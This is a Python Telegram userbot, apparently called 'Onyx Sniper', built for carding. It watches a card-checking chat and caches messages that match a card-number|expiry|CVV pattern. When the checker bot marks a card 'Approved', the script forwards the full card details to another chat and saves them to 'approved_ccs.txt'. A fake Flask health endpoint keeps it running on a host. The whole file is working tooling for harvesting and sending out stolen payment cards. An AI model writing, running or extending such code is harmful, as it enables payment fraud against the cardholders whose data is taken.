import os
import sys
import re
import asyncio
import threading
from flask import Flask
from dotenv import load_dotenv
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.errors import FloodWaitError

load_dotenv()
API_ID = int(os.getenv("API_ID", "0"))
API_HASH = os.getenv("API_HASH", "")
STRING_SESSION = os.getenv("STRING_SESSION", "")
SOURCE_CHAT = int(os.getenv("SOURCE_CHAT", "0"))
DESTINATION = os.getenv("DESTINATION", "")
BOT_NAME = os.getenv("BOT_NAME", "Sorano San")

TXT_FILE = "approved_ccs.txt"
client = TelegramClient(StringSession(STRING_SESSION), API_ID, API_HASH, connection_retries=10)
message_queue = asyncio.Queue()
cc_cache = {}
cc_pattern = re.compile(r'(\d{13,16}\|\d{2}\|\d{2,4}\|\d{3,4})')

# --- FAKE WEB SERVER FOR RENDER ---
app = Flask(__name__)
@app.route('/')
def health_check():
    return "Onyx Sniper is alive", 200
def run_web_server():
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 10000)))

# --- SNIPER LOGIC ---
async def queue_worker():
    while True:
        item = await message_queue.get()
        try:
            if item["type"] == "approved":
                final_text = f"🔥 **FULL CC:**\n`{item['full_cc']}`\n\n✅ **CHECK COMPLETED:**\n{item['bot_text']}"
                await client.send_message(DESTINATION, final_text, parse_mode='markdown')
                match = cc_pattern.search(item['full_cc'])
                if match:
                    with open(TXT_FILE, "a") as f:
                        f.write(f"{match.group(1)}\n")
            await asyncio.sleep(2.5) 
        except FloodWaitError as e:
            await asyncio.sleep(e.seconds + 2)
            await message_queue.put(item) 
        finally:
            message_queue.task_done()

async def main():
    await client.connect()
    print("[*] Logged in. Sniper Active.")
    source_entity = await client.get_entity(SOURCE_CHAT)

    @client.on(events.NewMessage(chats=source_entity.id))
    async def cache_dump(event):
        text = event.raw_text or ""
        if "/bt" in text.lower() or "|" in text:
            if event.sender and event.sender.first_name == BOT_NAME: return
            cc_cache[event.message.id] = text

    @client.on(events.MessageEdited(chats=source_entity.id))
    async def catch_edit(event):
        sender = await event.get_sender()
        if sender and sender.first_name == BOT_NAME:
            text = event.raw_text
            if text and "Status: Approved" in text and "SUSPECTED" not in text:
                full_cc = cc_cache.get(event.message.reply_to_msg_id, "Not found")
                await message_queue.put({"type": "approved", "full_cc": full_cc, "bot_text": text})

    asyncio.create_task(queue_worker())
    await client.run_until_disconnected()

if __name__ == "__main__":
    # Start Flask in a background thread
    threading.Thread(target=run_web_server, daemon=True).start()
    # Start the Sniper
    asyncio.run(main())
